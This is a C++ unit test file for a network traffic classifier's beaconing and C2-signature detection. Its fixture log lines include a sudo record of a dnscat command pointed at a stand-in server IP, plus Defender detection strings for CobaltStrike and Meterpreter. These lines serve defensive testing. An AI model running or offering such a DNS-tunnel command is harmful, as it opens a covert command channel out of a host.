// Traffic classifier (Phase 4) tests. Every case runs the shipped defaults
// through TrafficClassifier::classify, the same entry point process_report
// uses, with counter series and log lines shaped like what a real agent sends.
#include "test_util.h"
#include "traffic_classifier.h"

#include <cstdint>
#include <random>
#include <string>
#include <vector>

static int count_category(const std::vector<ThreatDetection>& v, const std::string& cat) {
    int n = 0;
    for (const auto& t : v) if (t.category == cat) ++n;
    return n;
}

static bool has_sub(const std::vector<ThreatDetection>& v, const std::string& sub) {
    for (const auto& t : v) if (t.sub_type == sub) return true;
    return false;
}

// The agent reports from a fixed 2000 ms sleep (CLIENT_SLEEP_MS) plus a few
// milliseconds of collection work, with a longer cycle when the 60 s process,
// connection and session scans run. That regularity belongs to the agent, not
// to anything the host does on the network, so it must never be reported as
// a C2 beacon.
static void agent_report_cadence_is_not_a_beacon() {
    ClassifierConfig cc;
    BaselineTracker::Config bc;
    TrafficClassifier cls(cc, bc);

    std::mt19937 rng(7);
    std::uniform_real_distribution<double> work_ms(2.0, 8.0);
    std::uniform_real_distribution<double> scan_ms(30.0, 90.0);
    std::uniform_int_distribution<int> traffic(20000, 60000);

    int64_t ts = 1800000000000LL;
    uint64_t in = 0, out = 0;
    int c2 = 0;
    for (int i = 0; i < 300; ++i) {          // ten minutes of an idle, healthy host
        double dt = 2000.0 + work_ms(rng) + ((i % 30 == 29) ? scan_ms(rng) : 0.0);
        ts += static_cast<int64_t>(dt);
        in += static_cast<uint64_t>(traffic(rng));
        out += static_cast<uint64_t>(traffic(rng));
        c2 += count_category(cls.classify(7001, ts, "192.0.2.2", in, out, 4.0, 35.0, "", {}),
                             "c2_beaconing");
    }
    std::printf("    c2_beaconing detections over 300 agent reports: %d\n", c2);
    CHECK(c2 == 0);
}

// The log-signature checks of the C2 detector are unaffected.
static void c2_log_signatures_still_fire() {
    ClassifierConfig cc;
    BaselineTracker::Config bc;
    TrafficClassifier cls(cc, bc);
    auto cs = cls.classify(1, 1000, "10.0.0.5", 1, 1, 1.0, 1.0,
        "MsMpEng: Threat Backdoor:Win64/CobaltStrike.NP!dha detected in C:\\Users\\Public\\beacon.dll\n", {});
    CHECK(has_sub(cs, "c2_known_framework"));
    auto msf = cls.classify(2, 1000, "10.0.0.5", 1, 1, 1.0, 1.0,
        "MsMpEng: Threat Trojan:Win64/Meterpreter.E detected in C:\\Windows\\Temp\\svch0st.exe\n", {});
    CHECK(has_sub(msf, "c2_known_framework"));
    auto dns = cls.classify(3, 1000, "10.0.0.5", 1, 1, 1.0, 1.0,
        "sudo: eve : TTY=pts/1 ; PWD=/home/eve ; USER=root ; COMMAND=/home/eve/dnscat --dns server=203.0.113.7\n", {});
    CHECK(has_sub(dns, "c2_dns_beacon"));
}

int main() {
    std::printf("test_traffic_classifier\n");
    agent_report_cadence_is_not_a_beacon();
    c2_log_signatures_still_fire();
    TEST_MAIN_RETURN();
}
